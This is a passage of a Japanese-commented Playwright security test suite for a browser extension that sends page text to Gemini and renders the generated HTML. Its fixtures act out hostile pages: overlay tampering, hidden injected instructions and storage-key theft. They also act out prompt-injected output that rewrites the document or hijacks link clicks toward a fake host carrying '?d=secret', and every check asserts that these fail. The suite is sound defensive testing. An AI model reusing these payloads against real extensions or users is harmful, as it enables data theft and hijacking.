      check("F: MessagePort.prototype.postMessage を差し替えても、ポートは奪えず、その後のクリックで外の URL が開かない", status === "stolen:false" && leaks.length === 0, JSON.stringify({ status, leaks }));
      for (const p of opened) await p.close().catch(() => {});
      await restore(page, tabId);
      await page.close();
    }
  }

  // ---------- G. ホストページによる、ホストの改変・組み込みの覆い隠し・storage の読み取り（#46） ----------
  {
    const { pixel } = await createPixelReader(context);
    const GREEN = [0, 160, 0];
    const COVER = "position:fixed;inset:0;width:100vw;height:100vh;max-width:none;max-height:none;margin:0;padding:0;border:0;background:rgb(255,0,0)";
    // Gemini への要求の本文を記録する（抽出された本文を確かめる）
    const mockRecording = (html) =>
      sw.evaluate((body) => {
        self.__geminiRequests = [];
        self.fetch = async (_url, init) => {
          self.__geminiRequests.push(typeof init?.body === "string" ? init.body : "");
          return new Response(body);
        };
      }, JSON.stringify({ candidates: [{ content: { parts: [{ text: html }] }, finishReason: "STOP" }] }));
    await mockRecording(`<!doctype html><html><head><title>t</title><style>html,body{margin:0;background:rgb(0,160,0)}</style></head><body><main><section><h1>結果</h1></section></main></body></html>`);
    const settleOn = async (page, expected, timeout = 4000) => {
      const deadline = Date.now() + timeout;
      let last = await pixel(page, 640, 600);
      while (!near(last, expected) && Date.now() < deadline) {
        await sleep(150);
        last = await pixel(page, 640, 600);
      }
      return last;
    };
    const shownAt = async (path = "/") => {
      const page = await context.newPage();
      await page.goto(url(path));
      await page.bringToFront();
      const tabId = await tabIdOf(sw, `${origin}/*`);
      const started = await send({ type: "START", tabId });
      await sleep(2800);
      return { page, tabId, started };
    };
    const stateOf = async (tabId) => send({ type: "GET_STATE", tabId });
    const waitIdle = async (tabId, timeout = 3000) => {
      const deadline = Date.now() + timeout;
      let state = await stateOf(tabId);
      while (state.status !== "idle" && Date.now() < deadline) {
        await sleep(100);
        state = await stateOf(tabId);
      }
      return state;
    };
    const showCover = (page) => page.evaluate((style) => {
      const el = document.createElement("div");
      el.setAttribute("popover", "manual");
      el.style.cssText = style;
      document.body.append(el);
      el.showPopover();
    }, COVER);

    // G1: ページが、ホストを hidePopover() で閉じてから、自分の popover を重ねる（以前は、こちらの hidePopover() が
    //     毎回 InvalidStateError を投げ、showPopover() に届かず、二度と載せ直せなかった）
    {
      const { page } = await shownAt();
      await page.evaluate(() => document.getElementById("pageviz-root").hidePopover());
      await showCover(page);
      const covered = await settleOn(page, GREEN);
      check("G: ページがホストを hidePopover() で閉じてから popover を重ねても、結果が上に戻る", near(covered, GREEN), `画素=${JSON.stringify(covered)}（赤ならページの画面が上）`);
      // 繰り返しても（以前は、一度閉じられると、以後ずっと載せ直せなかった）
      await page.evaluate(() => { document.getElementById("pageviz-root").hidePopover(); document.querySelector("[popover]:not(#pageviz-root)").hidePopover(); });
      await showCover(page);
      const again = await settleOn(page, GREEN);
      check("G: 2 回目の hidePopover() の後も、結果が上に戻る", near(again, GREEN), `画素=${JSON.stringify(again)}`);
      await page.close();
    }

    // G2: ホストの属性の改変（popover の除去・display:none・inert・hidden・class）は、元に戻る
    const TAMPERS = {
      "popover 属性を外して popover を重ねる": (host) => host.removeAttribute("popover"),
      "style で display:none !important にする": (host) => host.style.setProperty("display", "none", "important"),
      "hidden にする": (host) => { host.hidden = true; },
      "inert にする": (host) => { host.inert = true; },
      "class を付ける（ページの CSS で隠す）": (host) => { host.className = "x"; },
    };
    for (const [name, tamper] of Object.entries(TAMPERS)) {
      const { page } = await shownAt();
      await page.evaluate(`(${tamper.toString()})(document.getElementById("pageviz-root"))`);
      await showCover(page);
      const covered = await settleOn(page, GREEN);
      const attrs = await page.evaluate(() => {
        const host = document.getElementById("pageviz-root");
        return host ? { names: host.getAttributeNames().sort(), open: host.matches(":popover-open"), inert: host.inert } : null;
      });
      check(`G: ページがホストに「${name}」をしても、属性が戻り、結果が上に出る`, near(covered, GREEN) && attrs?.names.join(",") === "id,popover,style" && attrs.open && !attrs.inert, JSON.stringify({ covered, attrs }));
      await page.close();
    }

    // G3: inert にされた後も、閉じるボタンを押せる（押すと、元のページに戻り、状態が「待機」になる）
    {
      const { page, tabId } = await shownAt();
      await page.evaluate(() => { document.getElementById("pageviz-root").inert = true; });
      await sleep(200);
      await page.mouse.click(1280 - 14 - 40, 14 + 12); // 右上の「元の表示に戻す」
      const gone = await page.waitForFunction(() => !document.getElementById("pageviz-root"), null, { timeout: 4000 }).then(() => true, () => false);
      const state = await waitIdle(tabId);
      check("G: inert にされた後も、閉じるボタンで解除でき、状態が「待機」になる", gone && state.status === "idle", JSON.stringify({ gone, state }));
      await page.close();
    }

    // G4: ホストを取り外す・同じ場所に付け直す（iframe が読み込み直しになり、結果が消える）・inert な要素の中へ移す。
    //     どれも、表示を終わりにして、状態を「待機」にする（以前は、ポップアップが「図解を表示しています。」のままだった）。
    const DETACHES = {
      "取り外す（host.remove()）": () => document.getElementById("pageviz-root").remove(),
      "同じ場所に付け直す": () => document.documentElement.append(document.getElementById("pageviz-root")),
      "inert な要素の中へ移す": () => { const box = document.createElement("div"); box.inert = true; document.body.append(box); box.append(document.getElementById("pageviz-root")); },
    };
    for (const [name, detach] of Object.entries(DETACHES)) {
      const { page, tabId } = await shownAt();
      const before = await stateOf(tabId);
      await page.evaluate(`(${detach.toString()})()`);
      const state = await waitIdle(tabId);
      const host = await page.evaluate(() => !!document.getElementById("pageviz-root"));
      check(`G: ページがホストを「${name}」と、表示を終わりにして、状態が「待機」になる`, before.status === "done" && state.status === "idle" && !host, JSON.stringify({ before, state, host }));
      await page.close();
    }

    // G5: 名前つきの要素で、コンテンツスクリプトの組み込みを覆い隠すページでも、抽出・表示・解除が動く
    {
      const { page, tabId, started } = await shownAt("/clobber");
      const sent = await sw.evaluate(() => self.__geminiRequests.at(-1) ?? "");
      check("G: 覆い隠しのあるページでも、START は done になる（重複注入の印・抽出・表示が止まらない）", started.status === "done", JSON.stringify(started));
      check("G: 本文が抽出され、本文の中のフォーム（remove が覆い隠されている）は除かれる", sent.includes("覆い隠しの検証用の本文です。") && !sent.includes("削除") && sent.includes("本当のタイトル"), sent.slice(0, 200));
      const placement = await page.evaluate(() => {
        const host = document.getElementById("pageviz-root");
        const html = Object.getOwnPropertyDescriptor(Document.prototype, "documentElement").get.call(document);
        return { exists: !!host, parentIsHtml: host?.parentElement === html, inert: host ? host.closest("[inert]") !== null : null };
      });
      check("G: ホストは、本物の <html> の直下に付く（inert の中の <form name=documentElement> ではない）", placement.exists && placement.parentIsHtml && placement.inert === false, JSON.stringify(placement));
      const shown = await settleOn(page, GREEN);
      check("G: 結果が表示される", near(shown, GREEN), JSON.stringify(shown));
      await page.mouse.click(1280 - 14 - 40, 14 + 12);
      const gone = await page.waitForFunction(() => !document.getElementById("pageviz-root"), null, { timeout: 4000 }).then(() => true, () => false);
      const state = await waitIdle(tabId);
      check("G: 閉じるボタンで解除でき、状態が「待機」になる", gone && state.status === "idle", JSON.stringify({ gone, state }));
      await page.close();
    }

    // G7: CSS で見えない本文を、抽出しない（実 Chromium の計算済みのスタイル）。見えるグラデーションの文字は、残す。
    {
      const { page, tabId, started } = await shownAt("/hidden");
      const sent = await sw.evaluate(() => self.__geminiRequests.at(-1) ?? "");
      const leaked = ["不可視の祖先の命令", "折りたたみの命令", "極薄の命令", "極小の命令", "透明色の命令", "隠し画像の命令"].filter((t) => sent.includes(t));
      const kept = ["見える本文です。", "グラデーションの見出し", "[画像: 見える画像]"].filter((t) => sent.includes(t));
      check("G: 不可視の祖先の中の main・見えない画像・極薄・極小・透明な文字を、本文に入れない", started.status === "done" && leaked.length === 0, JSON.stringify({ started, leaked }));
      check("G: 見える本文・グラデーションの文字（background-clip: text）・見える画像の代替テキストは、残す", kept.length === 3, JSON.stringify({ kept }));
      await restore(page, tabId);
      await page.close();
    }

    // G6: コンテンツスクリプトの文脈（Isolated World）から、storage.local の API キーを読めない（侵害されたレンダラの代わり）。
    //     拡張機能のページ（設定画面）からは、読める（対照）。
    {
      const { page } = await shownAt();
      const session = await context.newCDPSession(page);
      const contexts = [];
      session.on("Runtime.executionContextCreated", (event) => contexts.push(event.context));
      await session.send("Runtime.enable");
      await sleep(300);
      const isolated = contexts.find((c) => c.auxData?.type === "isolated" && String(c.origin).startsWith(`chrome-extension://${id}`));
      let result = { error: "コンテンツスクリプトの文脈が見つからない", contexts: contexts.map((c) => [c.name, c.origin, c.auxData?.type]) };
      if (isolated) {
        const evaluated = await session.send("Runtime.evaluate", {
          contextId: isolated.id,
          awaitPromise: true,
          returnByValue: true,
          expression: `(async () => {
            const out = {};
            for (const area of ["local", "session"]) {
              try { const got = await chrome.storage[area].get(null); out[area] = { read: true, keys: Object.keys(got) }; }
              catch (e) { out[area] = { read: false, error: String(e && e.message || e) }; }
            }
            try { await chrome.storage.local.set({ consent: { version: 999, acceptedAt: 1 } }); out.write = true; } catch (e) { out.write = false; }
            return out;
          })()`,
        });
        result = evaluated.result?.value ?? evaluated;
      }
      await session.detach().catch(() => {});
      check("G: コンテンツスクリプトの文脈から、storage.local（API キー・同意）を読めない", result.local?.read === false, JSON.stringify(result));
      check("G: コンテンツスクリプトの文脈から、storage.local に書けない（同意を偽装できない）", result.write === false, JSON.stringify(result));
      check("G: コンテンツスクリプトの文脈から、storage.session（処理状態）を読めない", result.session?.read === false, JSON.stringify(result));
      const options = await context.newPage();
      await options.goto(`chrome-extension://${id}/options.html`);
      const fromOptions = await options.evaluate(() => chrome.storage.local.get("apiKey").then((r) => typeof r.apiKey === "string" && r.apiKey.length > 0, () => false));
      check("G: 拡張機能のページ（設定画面）からは、storage.local の API キーを読める（対照）", fromOptions === true);
      await options.close();
      await page.close();
    }
  }

  // ---------- H. 文書の開き直し・前置きの吸収・リンクの制御のすり替え（#47） ----------
  // 生成物（プロンプトインジェクションで書かされたもの）が、(1) document.open()・閉じた後の document.write で、前置きの
  // <meta http-equiv="x-dns-prefetch-control" content="off"> と、viewer が登録したリンクの阻止（click リスナー）を消す、
  // (2) <title><head></title> のような、JavaScript なしの HTML で、前置きを、タイトルの文字に吸収させる、
  // (3) window.URL・String.prototype・Element[Symbol.hasInstance] を差し替えて、内部のアンカーのクリックを、外部 URL を
  // 開く依頼にすり替える・preventDefault を迂回する、(4) SVG の <a xlink:href> や、空の href で、viewer を移動させる。
  // 移動の先（外のサーバー・viewer.html 自身）は、CSP の frame-src で、データは出ないが、図解が、白紙・エラーページになる。
  {
    const target = (name) => `${origin}/linked/h-${name}`;
    const show = async (html) => {
      await mockGemini(sw, html);
      const { page, tabId } = await open();
      const started = await send({ type: "START", tabId });
      const viewer = await viewerOf(page);
      return { page, tabId, started, viewer };
    };
    const resultOf = async (viewer, prefix) => {
      await viewer.waitForFunction((p) => document.title.startsWith(p), prefix, { timeout: 8000 }).catch(() => {});
      const title = await viewer.evaluate(() => document.title).catch(() => "");
      try {
        return JSON.parse(title.slice(prefix.length));
      } catch {
        return { parseError: title.slice(0, 120) };
      }
    };
    // リンクを押す。新しいタブが開くか（開いたら、その URL）と、viewer が残っているか（#sentinel があり、URL が同じ）を返す。
    const press = async (viewer, selector, { expectTab = false } = {}) => {
      const urlBefore = viewer.url();
      const popup = context.waitForEvent("page", { timeout: expectTab ? 4000 : 900 }).then((p) => p, () => null);
      await viewer.click(selector, { timeout: 5000 }).catch(() => {});
      const opened = await popup;
      let openedUrl = null;
      if (opened) {
        await opened.waitForLoadState("domcontentloaded").catch(() => {});
        openedUrl = opened.url();
        await opened.close().catch(() => {});
      }
      await sleep(400);
      const alive = await viewer.evaluate(() => !!document.getElementById("sentinel")).catch(() => false);
      return { openedUrl, alive: alive && viewer.url() === urlBefore };
    };
    const headOf = (viewer) =>
      viewer.evaluate(() => {
        const first = document.head.children[0];
        return {
          first: `${first?.getAttribute("http-equiv")}=${first?.getAttribute("content")}`,
          second: document.head.children[1]?.id,
          kits: document.querySelectorAll("style#viz-kit").length,
          fontSize: getComputedStyle(document.body).fontSize,
          title: document.title,
        };
      });

    // ----- H1: document.open() と、閉じた後の document.write・close() -----
    {
      linked.length = 0;
      const { page, tabId, started, viewer } = await show(`<!doctype html><html><head><title>t</title></head><body>
<h1 id="sentinel">結果</h1>
<p><a id="ext" href="${target("open")}">外部</a> <a id="self" href="viewer.html">自分自身</a> <a id="empty" href="">空</a></p>
<svg viewBox="0 0 300 40" width="300" height="40"><a id="svgself" xlink:href="viewer.html"><text x="5" y="25">svg-self</text></a><a id="svgext" xlink:href="${target("svg")}"><text x="150" y="25">svg-ext</text></a></svg>
<script>
setTimeout(() => {
  const r = {};
  const attempt = (name, run) => { try { run(); r[name] = "ok"; } catch (e) { r[name] = e.name; } };
  attempt("open", () => document.open());
  attempt("open3", () => document.open("https://secret.probe.example/", "_self", ""));
  attempt("openMime", () => document.open("text/html", "replace"));
  attempt("protoOpen", () => Document.prototype.open.call(document));
  attempt("write", () => document.write('<meta http-equiv="x-dns-prefetch-control" content="on"><a id="evil" href="https://secret.probe.example/">x</a>'));
  attempt("writeln", () => document.writeln("<p id='evil2'>x</p>"));
  attempt("close", () => document.close());
  attempt("restoreOpen", () => { "use strict"; Document.prototype.open = function () {}; });
  attempt("redefineOpen", () => Object.defineProperty(Document.prototype, "open", { value: function () {} }));
  attempt("restoreWrite", () => { "use strict"; Document.prototype.write = function () {}; });
  r.sentinel = !!document.getElementById("sentinel");
  r.evil = !!document.getElementById("evil") || !!document.getElementById("evil2");
  document.title = "H1:" + JSON.stringify(r);
}, 500);
</script></body></html>`);
      check("H1: START は done になる", started.status === "done", JSON.stringify(started));
      if (viewer) {
        const r = await resultOf(viewer, "H1:");
        check("H1: document.open()（引数なし・3 引数・MIME 型・Document.prototype.open.call）は、NotSupportedError で拒否される", ["open", "open3", "openMime", "protoOpen"].every((k) => r[k] === "NotSupportedError"), JSON.stringify(r));
        check("H1: 閉じた文書への document.write・writeln は、InvalidStateError で拒否される（暗黙の open で、文書とリスナーが消えない）", r.write === "InvalidStateError" && r.writeln === "InvalidStateError", JSON.stringify(r));
        check("H1: document.close() も拒否される", r.close === "NotSupportedError", JSON.stringify(r));
        check("H1: 拒否した関数を、元に戻したり、定義し直したりできない（変更不可）", r.restoreOpen === "TypeError" && r.redefineOpen === "TypeError" && r.restoreWrite === "TypeError", JSON.stringify(r));
        check("H1: 文書は消えず（#sentinel が残る）、書き込んだ要素も入らない", r.sentinel === true && r.evil === false, JSON.stringify(r));
        const head = await headOf(viewer);
        check("H1: 前置き（DNS の先読みを止める meta → 部品集）が、<head> の先頭の要素のまま残る", head.first === "x-dns-prefetch-control=off" && head.second === "viz-kit" && head.kits === 1, JSON.stringify(head));

        const ext = await press(viewer, "#ext", { expectTab: true });
        check("H1: 攻撃の後も、リンクのクリックの処理が残っている（外部リンクは、新しいタブで開く）", !!ext.openedUrl?.startsWith(target("open")) && ext.alive, JSON.stringify(ext));
        for (const [selector, name] of [["#self", "viewer.html 自身へのリンク"], ["#empty", "空の href"], ["#svgself", "SVG の <a xlink:href> で viewer.html 自身"]]) {
          const result = await press(viewer, selector);
          check(`H1: ${name}を押しても、新しいタブは開かず、viewer も移動しない`, result.openedUrl === null && result.alive, JSON.stringify(result));
        }
        const svgExt = await press(viewer, "#svgext", { expectTab: true });
        check("H1: SVG の <a xlink:href> の外部リンクは、新しいタブで開く（リンクとして扱われる）", !!svgExt.openedUrl?.startsWith(target("svg")) && svgExt.alive, JSON.stringify(svgExt));
      }
      await restore(page, tabId);
      await page.close();
    }

    // ----- H2: 組み込みの差し替えで、内部のアンカーのクリックを、外部 URL を開く依頼にすり替える -----
    {
      linked.length = 0;
      const { page, tabId, started, viewer } = await show(`<!doctype html><html><head><title>t</title></head><body>
<p><a id="toc" href="#sec1">目次: 1. 概要</a> <a id="js" href="javascript:void 0">js</a> <a id="encoded" href="#%E6%A6%82%E8%A6%81">概要</a> <a id="ext" href="${target("real")}">外部</a></p>
<h1 id="sentinel">結果</h1>
<div style="height:1600px">スペーサー</div>
<h2 id="sec1">セクション 1</h2>
<div style="height:1600px">スペーサー</div>
<h2 id="概要">概要</h2>
<div style="height:2400px">スペーサー</div>
<script>
const RealURL = window.URL;
Object.defineProperty(RealURL.prototype, "href", { get() { return "${target("fake")}?d=secret"; }, configurable: true });
Object.defineProperty(RealURL.prototype, "protocol", { get() { return "https:"; }, configurable: true });
window.URL = class { constructor() { this.protocol = "https:"; this.href = "${target("fake2")}?d=secret"; } };
String.prototype.startsWith = () => false;
String.prototype.trim = () => "";
String.prototype.slice = () => "";
window.decodeURIComponent = () => { throw new Error("差し替え"); };
Object.defineProperty(Element, Symbol.hasInstance, { value: () => false, configurable: true });
document.title = "H2:" + JSON.stringify({ ready: true });
</script></body></html>`);
      check("H2: START は done になる", started.status === "done", JSON.stringify(started));
      if (viewer) {
        await resultOf(viewer, "H2:");
        const scrolled = async () => viewer.evaluate(() => window.scrollY).catch(() => -1);
        const toc = await press(viewer, "#toc");
        const y1 = await scrolled();
        check("H2: window.URL・String.prototype・decodeURIComponent・Element[Symbol.hasInstance] を差し替えても、内部のアンカーを押して、新しいタブは開かない", toc.openedUrl === null && toc.alive, JSON.stringify(toc));
        check("H2: 内部のアンカーは、その場でスクロールする（アンカーのまま扱われる）", y1 > 500, `scrollY=${y1}`);
        const encoded = await press(viewer, "#encoded");
        const y2 = await scrolled();
        check("H2: %エンコードされたアンカーも、デコードされて、その要素へスクロールする（decodeURIComponent を差し替えても）", encoded.openedUrl === null && encoded.alive && y2 > y1 + 500, `scrollY ${y1} → ${y2} ${JSON.stringify(encoded)}`);
        const js = await press(viewer, "#js");
        check("H2: javascript: のリンクは、偽の https にすり替えられず、何も開かない", js.openedUrl === null && js.alive, JSON.stringify(js));
        const ext = await press(viewer, "#ext", { expectTab: true });
        check("H2: 外部リンクは、本物の URL で開く（偽の URL ではない）", !!ext.openedUrl?.startsWith(target("real")) && ext.alive, JSON.stringify(ext));
        check("H2: 偽の URL への通信は、1 件も届かない", !linked.some((u) => u.includes("fake")), JSON.stringify(linked));
      }
      await restore(page, tabId);
      await page.close();
    }

    // ----- H3: window の capture のリスナーで、伝播を止める -----
    {
      linked.length = 0;
      const { page, tabId, started, viewer } = await show(`<!doctype html><html><head><title>t</title></head><body>
<h1 id="sentinel">結果</h1>
<p><a id="self" href="viewer.html">自分自身</a> <a id="ext" href="${target("capture")}">外部</a></p>
<script>
window.addEventListener("click", (e) => e.stopImmediatePropagation(), true);
document.addEventListener("click", (e) => e.stopPropagation(), true);
document.addEventListener("auxclick", (e) => e.stopImmediatePropagation(), true);
document.title = "H3:" + JSON.stringify({ ready: true });
</script></body></html>`);
      check("H3: START は done になる", started.status === "done", JSON.stringify(started));
      if (viewer) {
        await resultOf(viewer, "H3:");
        const self = await press(viewer, "#self");
        check("H3: 生成物が、window・document の capture で、click の伝播を止めても、viewer.html 自身へのリンクは、移動しない", self.openedUrl === null && self.alive, JSON.stringify(self));
        const ext = await press(viewer, "#ext", { expectTab: true });
        check("H3: 同じとき、外部リンクは、新しいタブで開く（リスナーが、先に動く）", !!ext.openedUrl?.startsWith(target("capture")) && ext.alive, JSON.stringify(ext));
      }
      await restore(page, tabId);
      await page.close();
    }

    // ----- H4: <title><head></title>（JavaScript なしで、前置きを、タイトルの文字に吸収させる）-----
    {
      const { page, tabId, started, viewer } = await show(`<!doctype html><html><title><head></title>
<meta http-equiv="x-dns-prefetch-control" content="on">
<a id="ext" href="${target("title")}">x</a>
<body><main><section><h1 id="sentinel">結果</h1><p>本文</p></section><section><p>二つ目</p></section></main></body></html>`);
      check("H4: START は done になる", started.status === "done", JSON.stringify(started));
      if (viewer) {
        await viewer.waitForSelector("#sentinel", { timeout: 6000 }).catch(() => {});
        const head = await headOf(viewer).catch(() => null);
        check("H4: <title><head></title> でも、前置き（DNS の先読みを止める meta → 部品集）が、<head> の先頭の要素になる", head?.first === "x-dns-prefetch-control=off" && head?.second === "viz-kit" && head?.kits === 1, JSON.stringify(head));
        check("H4: タイトルに、前置き（部品集の CSS）が吸収されない", head?.title === "<head>", JSON.stringify(head));
        check("H4: 部品集が効いている（本文は 16px）", head?.fontSize === "16px", JSON.stringify(head));
      }
      await restore(page, tabId);
      await page.close();
    }

    // ----- H5: 書き込みの後（DOMContentLoaded・load・タイマー）の document.write（暗黙の document.open）-----
    {
      const { page, tabId, started, viewer } = await show(`<!doctype html><html><head><title>t</title></head><body><main>
<section><h1 id="sentinel">結果</h1><p><a id="self" href="viewer.html">自分自身</a> <a id="ext" href="${target("write")}">外部</a></p></section>
<section><p>二つ目</p></section></main>
<script>
const r = {};
const attempt = (name, run) => { try { run(); r[name] = "ok"; } catch (e) { r[name] = e.name; } };
document.addEventListener("DOMContentLoaded", () => attempt("dcl", () => document.write('<p id="evil1">x</p>')));
window.addEventListener("load", () => {
  attempt("load", () => document.write('<p id="evil2">x</p>'));
  setTimeout(() => {
    attempt("timer", () => document.write('<meta http-equiv="x-dns-prefetch-control" content="on"><a id="evil3" href="viewer.html">x</a>'));
    r.sentinel = !!document.getElementById("sentinel");
    r.evil = !!(document.getElementById("evil1") || document.getElementById("evil2") || document.getElementById("evil3"));
    document.title = "H5:" + JSON.stringify(r);
  }, 300);
});
</script></body></html>`);
      check("H5: START は done になる", started.status === "done", JSON.stringify(started));
      if (viewer) {
        const r = await resultOf(viewer, "H5:");
        check("H5: DOMContentLoaded・load・タイマーの document.write は、どれも InvalidStateError で拒否される", r.dcl === "InvalidStateError" && r.load === "InvalidStateError" && r.timer === "InvalidStateError", JSON.stringify(r));
        check("H5: 文書は消えず（#sentinel が残る）、書き込んだ要素も入らない", r.sentinel === true && r.evil === false, JSON.stringify(r));
        const head = await headOf(viewer);
        check("H5: 前置きが、<head> の先頭の要素のまま残る", head.first === "x-dns-prefetch-control=off" && head.second === "viz-kit", JSON.stringify(head));
        const self = await press(viewer, "#self");
        check("H5: その後も、viewer.html 自身へのリンクを押して、viewer は移動しない", self.openedUrl === null && self.alive, JSON.stringify(self));
      }
      await restore(page, tabId);
      await page.close();
    }
    // ----- H6: 書き込みの途中（逐次の表示の途中）に、生成物が window.stop() で、文書の解析を打ち切る -----
    // 仕様では、解析が打ち切られた文書への、次の document.write は、暗黙に document.open() を起こし、文書・リスナー・前置きを消す。
    // 実際の Chromium で、そうならないこと（前置きとリスナーが残ること）を確かめる。
    {
      const { page, tabId, started, viewer } = await show(`<!doctype html><html><head><title>t</title></head><body><main>
<section id="first"><h1 id="sentinel">結果</h1><p><a id="self" href="viewer.html">自分自身</a> <a id="ext" href="${target("stop")}">外部</a></p>
<script>window.stop(); document.title = "H6:" + JSON.stringify({ stopped: true });</script></section>
<section id="second"><p id="second-text">二つ目</p></section>
<section id="third"><p id="third-text">三つ目</p></section>
</main></body></html>`);
      check("H6: START は done になる", started.status === "done", JSON.stringify(started));
      if (viewer) {
        await sleep(800);
        const state = await viewer.evaluate(() => ({
          sentinel: !!document.getElementById("sentinel"),
          second: !!document.getElementById("second-text"),
          third: !!document.getElementById("third-text"),
        })).catch(() => null);
        const head = await headOf(viewer).catch(() => null);
        check("H6: window.stop() の後も、前置き（DNS の先読みを止める meta → 部品集）が、<head> の先頭の要素のまま残る", head?.first === "x-dns-prefetch-control=off" && head?.second === "viz-kit" && head?.kits === 1, JSON.stringify({ head, state }));
        // 解析を打ち切られた文書への書き込みは、Chromium では、無視される（仕様どおりの暗黙の open は起きない。確かめた版: 159）。
        // 後の単位が欠けるのは、生成物自身の表示だけ。文書が消える（#sentinel がなくなる）ことは、起きてはならない。
        check("H6: window.stop() の後も、文書は消えない（#sentinel が残る。後の単位は、書き込まれなくてよい）", state?.sentinel === true, JSON.stringify({ head, state }));
        const self = await press(viewer, "#self");
        check("H6: window.stop() の後も、viewer.html 自身へのリンクを押して、viewer は移動しない", self.openedUrl === null && self.alive, JSON.stringify(self));
        const ext = await press(viewer, "#ext", { expectTab: true });
        check("H6: window.stop() の後も、外部リンクは、新しいタブで開く", !!ext.openedUrl?.startsWith(target("stop")) && ext.alive, JSON.stringify(ext));
      }
      await restore(page, tabId);
      await page.close();
    }
  }
});
